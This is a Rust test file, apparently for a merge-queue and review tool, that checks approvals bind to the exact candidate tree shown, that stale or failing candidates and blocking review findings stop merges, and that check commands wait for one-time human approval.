    let tree = format!("{}^{{tree}}", cut.candidate);
    let newer = git(
        f.root(),
        &["commit-tree", &tree, "-p", &cut.base, "-m", "again"],
    );
    let shown = f.reports(&cut.base, &newer).await.cut.unwrap();
    let taken = f.host.dir.join(format!("merges/{}.{newer}", f.task));
    std::fs::create_dir_all(taken.join("a file is in it")).unwrap();
    let refused = f
        .decide(Verdict::Approve, None, Some(&shown), None)
        .await
        .unwrap_err();
    assert!(
        refused.message.contains("Nothing was approved"),
        "{}",
        refused.message
    );
    assert!(
        f.queue().is_empty(),
        "the older approval is not of this one"
    );
}

/// Run a step whose one check waits until `meanwhile` has ended.
async fn while_it_is_checked(
    f: &Fixture,
    window: &Window,
    meanwhile: impl std::future::Future<Output = ()>,
) -> merge_queue::Ended {
    let (began, go) = (f.dir.path().join("began"), f.dir.path().join("go"));
    f.check_with(&format!(
        "sh -c 'touch {}; until test -f {}; do sleep 0.05; done'",
        began.display(),
        go.display()
    ));
    let host = window.host(f);
    let step = merge_queue::step(
        &host,
        f.checks(rules_engine::Effect::Allow),
        Arc::new(|| panic!("no session is open")),
    );
    let beside = async {
        while !began.exists() {
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
        meanwhile.await;
    };
    let both = async { tokio::join!(step, beside) };
    tokio::time::timeout(std::time::Duration::from_secs(30), both)
        .await
        .expect("the step ended")
        .0
        .unwrap()
        .unwrap()
}

#[tokio::test]
async fn an_approval_given_while_the_candidate_is_checked_changes_nothing_in_its_checkout() {
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("other", "main moved").await;
    let window = Window::new(&f);
    let ended = while_it_is_checked(&f, &window, async {
        let refused = f
            .decide(Verdict::Approve, None, Some(&cut), None)
            .await
            .unwrap_err();
        assert!(refused.message.contains("Another merge"), "{refused:?}");
        std::fs::write(f.dir.path().join("go"), "").unwrap();
    })
    .await;
    assert!(ended.merged, "{}", ended.said);
}

#[tokio::test]
async fn checks_recorded_since_the_candidates_own_do_not_let_it_merge() {
    let Some(f) = Fixture::new() else { return };
    f.queued_behind("other", "main moved").await;
    let window = Window::new(&f);
    let ended = while_it_is_checked(&f, &window, async {
        // Held, so the step stands between its checks and its merge.
        let _serial = window.serial.lock().await;
        std::fs::write(f.dir.path().join("go"), "").unwrap();
        let board = &f.host.board;
        while board.task_gates(&f.task).unwrap().is_empty() {
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
        tokio::time::sleep(std::time::Duration::from_millis(300)).await;
        // What another window's run in an earlier attempt's checkout writes.
        let mut passed = board.task_gates(&f.task).unwrap().remove(0);
        passed.at = tervin_core::now();
        board.begin_task_gates(&f.task, "another").unwrap();
        assert!(board.record_task_gate(&f.task, "another", &passed).unwrap());
    })
    .await;
    assert!(
        !ended.merged && ended.said.contains("changed since they ran"),
        "{ended:?}"
    );
}

#[tokio::test]
async fn an_approval_of_a_candidate_orbit_has_replaced_merges_nothing() {
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("other", "main moved").await;
    // The run went on in a terminal, and Review read its report again.
    let tree = format!("{}^{{tree}}", cut.candidate);
    let newer = git(
        f.root(),
        &["commit-tree", &tree, "-p", &cut.base, "-m", "again"],
    );
    let shown = f.reports(&cut.base, &newer).await.cut.unwrap();
    assert_eq!(shown.candidate, newer);

    let ended = f.next().await;
    assert!(
        !ended.merged && ended.said.contains("not what was approved"),
        "{ended:?}"
    );
    assert_eq!(git(f.root(), &["show", "HEAD:source"]), "base");
    // What Review shows now is approved in its place, and the first checkout goes.
    f.approve(&shown).await;
    assert!(f.waiting_in().display().to_string().ends_with(&newer));
    let ended = f.next().await;
    assert!(ended.merged, "{}", ended.said);
}

#[tokio::test]
async fn a_verify_that_fails_after_the_approval_stops_a_queued_candidate() {
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("other", "main moved").await;
    f.verify_fails_on(&f.tree(&cut.candidate)).await;
    let ended = f.next().await;
    assert!(!ended.merged && ended.said.contains("FAIL"), "{ended:?}");
    assert_eq!(git(f.root(), &["show", "HEAD:source"]), "base");
}

#[tokio::test]
async fn a_check_of_a_candidate_waits_for_a_person_who_can_neither_edit_it_nor_allow_it_for_good() {
    let Some(f) = Fixture::new() else { return };
    f.queued_behind("other", "main moved").await;
    f.check_with("sh -c 'exit 0'");
    let window = Window::new(&f);
    let checks = f.checks(rules_engine::Effect::RequireApproval);
    let rules = checks.rules.clone();
    let host = window.host(&f);
    let step = merge_queue::step(&host, checks, Arc::new(|| panic!("no session is open")));
    let meanwhile = async {
        while rules.pending_count() == 0 {
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
        let request = rules.pending_requests().remove(0);
        assert_eq!(request.thread_id, None);
        assert_eq!(
            request.available_scopes,
            [rules_engine::ApprovalScope::Once]
        );
        let edited = rules.resolve(
            &request.id,
            rules_engine::ApprovalOutcome::EditAndRun {
                command: "sh -c 'exit 0' # mine".into(),
            },
        );
        assert!(matches!(
            edited,
            rules_engine::ResolveResult::Refused { .. }
        ));
        // A Send back withdraws the question, and the step takes the checkout with it.
        work::give_verdict(
            window.host(&f),
            &f.task,
            None,
            Verdict::SendBack,
            Some("not yet"),
        )
        .await
        .unwrap();
    };
    let both = async { tokio::join!(step, meanwhile) };
    let (ended, ()) = tokio::time::timeout(std::time::Duration::from_secs(30), both)
        .await
        .expect("the step let go of the repository");
    assert!(!ended.unwrap().unwrap().merged);
    assert_eq!(rules.pending_count(), 0);
    assert_eq!(f.branches(), "main");
    assert!(orbit::merge_paths(&f.host.dir).is_empty());
}

#[tokio::test]
async fn circuit_breaker_is_asked_about_a_session_in_a_candidates_checkout() {
    let Some(f) = Fixture::new() else { return };
    f.queued_behind("other", "main moved").await;
    std::fs::create_dir_all(f.root().join(".git/info")).unwrap();
    std::fs::write(f.root().join(".git/info/exclude"), ".claude/\n").unwrap();
    let open = f.waiting_in().join(".claude/circuit-breaker");
    std::fs::create_dir_all(&open).unwrap();
    std::fs::write(open.join("state.json"), "{}").unwrap();
    let window = Window::new(&f);
    let ended = merge_queue::step(
        &window.host(&f),
        f.checks(rules_engine::Effect::Allow),
        Arc::new(|| Err("`cb` was not found.".into())),
    )
    .await
    .unwrap()
    .unwrap();
    assert!(
        ended.merged && ended.said.contains("not read: `cb` was not found."),
        "{ended:?}"
    );
}

#[tokio::test]
async fn a_blocking_finding_of_review_voices_on_a_candidate_stops_its_merge() {
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("other", "main moved").await;
    // Kept as the command keeps one, in the report shape `merge_queue.rs` names.
    let sheet = review_voice_run::Sheet {
        id: "sheet".into(),
        command: "review-voice review".into(),
        version: "1.30.0".into(),
        claude: "/nowhere/claude".into(),
        claude_config_dir: None,
        repository: "local/project".into(),
        base: "main".into(),
        merge_base: cut.base.clone(),
        head: cut.candidate.clone(),
        diff: String::new(),
        reviewed: vec!["source".into()],
        left_out: vec![],
        conventions: vec![],
        unread: vec![],
        store: "/nowhere".into(),
    };
    let report = serde_json::json!({
        "exitCode": 0, "runId": "rv-1", "head": cut.candidate, "held": [],
        "findings": [{"findingId": "rv_01", "severity": "blocking", "path": "source", "line": 1, "text": "wrong"}],
    });
    let done = review_voice_run::Reviewed {
        output: tervin_app::review_voice::Output {
            exit: Some(0),
            stdout: report.to_string(),
            ..Default::default()
        },
        as_shown: Some(true),
        ledger: None,
        kept: None,
    };
    review_voice_run::keep(&f.host.board, &f.host.store, &f.task, &sheet, &done);
    let ended = f.next().await;
    assert!(
        !ended.merged && ended.said.contains("blocking finding"),
        "{ended:?}"
    );
    // Nor does approving the same candidate again.
    f.approve(&cut).await;
    let ended = f.next().await;
    assert!(ended.said.contains("blocking finding"), "{ended:?}");
    assert_eq!(git(f.root(), &["show", "HEAD:source"]), "base");
}

#[tokio::test]
async fn a_checkout_with_changes_is_refused_before_a_branch_is_cut() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    let cut = f.reported_cut().await;
    std::fs::write(f.root().join("source"), "unsaved work\n").unwrap();
    let refused = f
        .decide(Verdict::Approve, None, Some(&cut), None)
        .await
        .unwrap_err();
    assert!(refused.message.contains("clean"), "{}", refused.message);
    assert_eq!(f.branches(), "main");
    assert_eq!(
        std::fs::read_to_string(f.root().join("source")).unwrap(),
        "unsaved work\n"
    );
}

// --------------------------------------------- the tree an override reason answers (018)

#[tokio::test]
async fn a_reason_written_over_one_tree_does_not_approve_another() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    let cut = f.reported_cut().await;
    // Verified again since the person was shown a FAIL on another tree.
    let tree = f.tree(&cut.candidate);
    f.verify_fails_on(&tree).await;
    let refused = f
        .decide(
            Verdict::Approve,
            None,
            Some(&cut),
            Some(&over("Flaky", TREE)),
        )
        .await
        .unwrap_err();
    assert_eq!(refused.code, "orbit_verify_refuses");
    assert!(
        refused.message.contains("for another Orbit verify"),
        "{}",
        refused.message
    );
    assert!(f.host.board.verdicts(&f.task).unwrap().is_empty());
    f.decide(
        Verdict::Approve,
        None,
        Some(&cut),
        Some(&over("Flaky", &tree)),
    )
    .await
    .unwrap();
    let note = f.host.board.verdicts(&f.task).unwrap()[0].note.clone();
    assert_eq!(
        note.unwrap(),
        format!("Orbit verify: FAIL on {tree}, as reported by orbit. Override reason: Flaky")
    );
    // What Review reads so as not to ask at a merge for what was given here.
    let run = orbit::runs(&f.host).unwrap().remove(0);
    assert_eq!(run.overridden_tree, Some(tree));
}

#[tokio::test]
async fn a_failed_verify_of_a_replaced_candidate_asks_for_another_verify_and_not_a_reason() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    let cut = f.reported_cut().await;
    f.verify_fails_on(TREE).await;
    let refused = f
        .decide(
            Verdict::Approve,
            None,
            Some(&cut),
            Some(&over("Flaky", TREE)),
        )
        .await
        .unwrap_err();
    assert!(
        refused.message.contains("Verify with Orbit again"),
        "{}",
        refused.message
    );
    assert_eq!(f.status(), TaskStatus::InReview);
}

// --------------------------------- whose work is in Review (review round 1, feat-orbit-018c)

#[tokio::test]
async fn a_task_taken_up_again_without_a_checkout_is_not_approved_as_orbits_last_candidate() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    let cut = f.reported_cut().await;
    f.decide(Verdict::SendBack, Some("Again"), None, None)
        .await
        .unwrap();
    for to in [TaskStatus::InProgress, TaskStatus::InReview] {
        f.host
            .board
            .move_task(&f.task, to, &MoveActor::Person, None, tervin_core::now())
            .unwrap();
    }
    for shown in [None, Some(&cut)] {
        let refused = f
            .decide(Verdict::Approve, None, shown, None)
            .await
            .unwrap_err();
        assert_eq!(refused.code, "orbit_candidate_unmerged");
    }
    assert_eq!(f.status(), TaskStatus::InReview);
}

#[tokio::test]
async fn orbits_work_a_person_put_in_review_is_still_orbits() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    let mut task = f.host.board.task(&f.task).unwrap().unwrap();
    task.worktree = Some(f.dir.path().join("old").display().to_string());
    task.branch = Some("tervin/old".into());
    f.host.board.update_task(&task).unwrap();
    // Before Orbit's own status was read, so the last moves are the person's.
    for to in [TaskStatus::InProgress, TaskStatus::InReview] {
        f.host
            .board
            .move_task(&f.task, to, &MoveActor::Person, None, tervin_core::now())
            .unwrap();
    }
    let cut = f.reported_cut().await;
    f.decide(Verdict::Approve, None, Some(&cut), None)
        .await
        .unwrap();
    assert_eq!(git(f.root(), &["show", "HEAD:source"]), "the candidate");
}

#[tokio::test]
async fn orbits_work_whose_record_cannot_be_read_is_not_done_with_nothing_merged() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    std::fs::write(f.host.dir.join(format!("{RUN}.json")), "{").unwrap();
    let refused = f
        .decide(Verdict::Approve, None, None, None)
        .await
        .unwrap_err();
    assert_eq!(refused.code, "orbit_candidate_unmerged");
    assert_eq!(f.status(), TaskStatus::InReview);
}

#[tokio::test]
async fn a_report_asked_for_before_a_resume_is_not_kept_after_it() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    let run = f.launch().await;
    f.answer("report", &fixture("report-null-branch.json"), 0);
    f.control("report", "sleep", "2");
    f.answer("questions", "[]", 0);
    let (report, ()) = tokio::join!(orbit::report(&f.host, &f.task), async {
        // Asked while the report is still being answered.
        while !f.verbs().iter().any(|v| v == "report") {
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
        orbit::resume(&f.host, &f.task).await.unwrap();
        orbit::settle(&f.host, &run);
    });
    report.unwrap();
    let kept = std::fs::read_to_string(f.host.dir.join(format!("{RUN}.json"))).unwrap();
    assert!(kept.contains("SUCCEEDED"), "{kept}");
    assert!(!kept.contains("orbit.final/1"), "{kept}");
}

#[tokio::test]
async fn a_launch_a_tool_asked_for_carries_no_orbit_report() {
    let Some(f) = Fixture::new() else { return };
    f.sent_back_with_a_report().await;
    // `tervin ctl launch-task`: nobody is shown the prompt.
    let (_, sent) = f.next_launch_as(|prepared| prepared.launched_by_external("agent-x"));
    assert!(sent.contains("Review note: Bound the cache"), "{sent}");
    assert!(!sent.contains("## Reported by orbit"), "{sent}");
}

#[tokio::test]
async fn a_routines_launch_carries_no_orbit_report() {
    let Some(f) = Fixture::new() else { return };
    f.sent_back_with_a_report().await;
    let board = &f.host.board;
    let mut draft = tervin_work::RoutineDraft {
        id: None,
        name: "Nightly".into(),
        at: "02:00".into(),
        days: vec![tervin_work::Day::Mon],
        profile_id: "fixture".into(),
        enabled: false,
    };
    let project = work::project_key(f.root());
    let mut save = |on| {
        draft.enabled = on;
        let now = tervin_core::now();
        let saved = board.save_routine(&project, &draft, (None, None), now);
        draft.id = saved.as_ref().ok().map(|r| r.id.clone());
        saved.unwrap()
    };
    save(false);
    let routine = save(true);
    let (_, sent) = f.next_launch_as(|prepared| prepared.launched_by_routine(&routine));
    assert!(sent.contains("Review note: Bound the cache"), "{sent}");
    assert!(!sent.contains("## Reported by orbit"), "{sent}");
}
